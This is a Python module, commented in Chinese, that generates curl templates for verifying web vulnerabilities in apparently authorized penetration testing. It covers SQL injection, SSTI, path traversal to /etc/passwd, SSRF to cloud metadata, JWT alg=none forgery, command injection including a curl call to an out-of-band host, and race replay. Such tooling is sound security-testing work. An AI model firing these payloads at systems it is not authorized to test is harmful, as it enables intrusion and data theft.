"""PoC 验证骨架生成器（poc_scaffold）：按漏洞类别生成可直接改写的最小无害验证骨架。

仅生成文本模板（curl / 说明 / 核验要点），不执行任何请求。
支持：sqli / ssti / lfi / ssrf / idor / jwt / upload / cmdi / race。
"""
from __future__ import annotations

from typing import Any
from urllib.parse import quote

KINDS = ("sqli", "ssti", "lfi", "ssrf", "idor", "jwt", "upload", "cmdi", "race")


def _q(s: str) -> str:
    return '"' + str(s or "").replace('"', '\\"') + '"'


def build_poc_scaffold(
    kind: str, url: str, *, param: str = "", method: str = "GET",
    token: str = "", extra: dict[str, Any] | None = None,
) -> dict[str, Any]:
    k = str(kind or "").strip().lower()
    if k not in KINDS:
        return {"ok": False, "error": f"不支持的 kind `{kind}`，可选：{list(KINDS)}"}
    u = str(url or "").strip()
    if not u.startswith(("http://", "https://")):
        return {"ok": False, "error": "url 必须以 http:// 或 https:// 开头"}
    p = str(param or "id").strip() or "id"
    meth = str(method or "GET").upper()
    auth = f" -H {_q('Authorization: Bearer ' + token)}" if token else ""
    extra = extra if isinstance(extra, dict) else {}
    base = f"curl -s -i -X {meth}{auth} "

    def get_with(value: str) -> str:
        if "?" in u:
            return f"{base}{_q(u + '&' + p + '=' + quote(value, safe=''))}"
        return f"{base}{_q(u + '?' + p + '=' + quote(value, safe=''))}"

    templates: list[dict[str, str]] = []
    if k == "sqli":
        templates = [
            {"title": "良性基线", "curl": get_with("1"), "notes": "先确认正常响应作为对照"},
            {"title": "单引号报错边界", "curl": get_with("1'"), "notes": "寻找 SQLSTATE/语法报错差异"},
            {"title": "布尔盲注差异", "curl": get_with("1' AND '1'='1"), "notes": "对比 AND '1'='2' 的响应差异"},
            {"title": "时间盲注（5s）", "curl": get_with("1' AND SLEEP(5)-- -"), "notes": "对比耗时是否稳定增加 >=4s"},
        ]
    elif k == "ssti":
        templates = [
            {"title": "算术回显探测", "curl": get_with("{{7*7}}"), "notes": "响应出现 49 说明模板表达式被执行"},
            {"title": "字符串乘法确认", "curl": get_with("{{'riddle'*2}}"), "notes": "出现 riddleriddle 进一步确认"},
            {"title": "配置对象探测", "curl": get_with("{{7*'7'}}"), "notes": "区分 Jinja2(7777777) 与 Twig(49)"},
        ]
    elif k == "lfi":
        templates = [
            {"title": "相对路径穿越", "curl": get_with("../../../../etc/passwd"), "notes": "命中 root:x:0:0: 即成立"},
            {"title": "URL 编码穿越", "curl": get_with("%2e%2e%2f%2e%2e%2fetc%2fpasswd"), "notes": "绕过简单过滤"},
            {"title": "PHP 包装器", "curl": get_with("php://filter/convert.base64-encode/resource=index.php"), "notes": "读取源码 base64 回显"},
        ]
    elif k == "ssrf":
        cb = str(extra.get("callback_url") or "http://<你的 OOB 地址>/ssrf")
        templates = [
            {"title": "元数据探测", "curl": get_with("http://169.254.169.254/latest/meta-data/"), "notes": "云元数据未拦截时可读实例信息"},
            {"title": "带外回连验证", "curl": get_with(cb), "notes": "配合 oob_generate_token/oob_check 确认服务端真实出网"},
            {"title": "内网端口探测", "curl": get_with("http://127.0.0.1:80/"), "notes": "仅证明可达，需用 OOB 或内容差异实证"},
        ]
    elif k == "idor":
        templates = [
            {"title": "当前身份基线", "curl": get_with(str(extra.get("my_id") or "1001")), "notes": "记录自己可访问对象的响应"},
            {"title": "他人对象遍历", "curl": get_with(str(extra.get("other_id") or "1002")), "notes": "切换 ID 读取他人数据；对比响应结构"},
            {"title": "匿名对照", "curl": f"curl -s -i {_q(u + '?' + p + '=1002')}", "notes": "匿名返回 401 且登录后 200 则说明仅缺对象级鉴权"},
        ]
    elif k == "jwt":
        templates = [
            {"title": "原令牌基线", "curl": f"curl -s -i {_q(u)}{auth}", "notes": "记录有效令牌响应"},
            {"title": "alg=none 篡改", "curl": f"curl -s -i -H {_q('Authorization: Bearer eyJhbGciOiJub25lIn0.' + str(extra.get('payload') or 'eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9') + '.')} {_q(u)}", "notes": "签名段留空，观察是否仍 200"},
            {"title": "弱密钥候选（仅授权靶场）", "curl": f"curl -s -i {_q(u)}{auth}", "notes": "离线校验弱密钥，不在线上爆破"},
        ]
    elif k == "upload":
        templates = [
            {"title": "无害文本上传", "curl": f"curl -s -i {auth.strip()} -F {_q('file=@test.txt;filename=test.txt')} {_q(u)}", "notes": "验证上传接口与回显路径"},
            {"title": "双扩展名/大小写变体", "curl": f"curl -s -i {auth.strip()} -F {_q('file=@test.txt;filename=test.php.txt')} {_q(u)}", "notes": "观察是否允许危险扩展名"},
            {"title": "回取验证", "curl": "curl -s -i <上传返回的文件 URL>", "notes": "必须能取回内容才证明落地"},
        ]
    elif k == "cmdi":
        templates = [
            {"title": "分号命令回显", "curl": get_with(";id"), "notes": "响应出现 uid= 即成立"},
            {"title": "管道命令回显", "curl": get_with("|id"), "notes": "过滤分号时尝试管道符"},
            {"title": "带外 DNS/HTTP 验证", "curl": get_with(";curl http://<OOB>/cmdi"), "notes": "无回显场景用 OOB 确认执行"},
        ]
    elif k == "race":
        templates = [
            {"title": "并发重复提交（原样重放 N 次）", "curl": f"# 并发重放：seq 1 20 | xargs -P20 -I{{}} {base}{_q(u)}", "notes": "对比第 1 次与第 2..N 次响应；仅用于授权靶场/测试余额"},
            {"title": "最后时刻并发（HTTP/2 single-packet）", "curl": f"# 参考：将同一请求在单个 TCP 包内并发发送；目标：优惠券/提现/点赞计数", "notes": "禁止对生产资金接口做无授权压测"},
        ]

    return {
        "ok": True, "kind": k, "url": u, "param": p, "method": meth,
        "templates": templates,
        "discipline": "只提交能复现的真实响应证据；先 baseline 后验证，避免破坏性写操作。",
    }
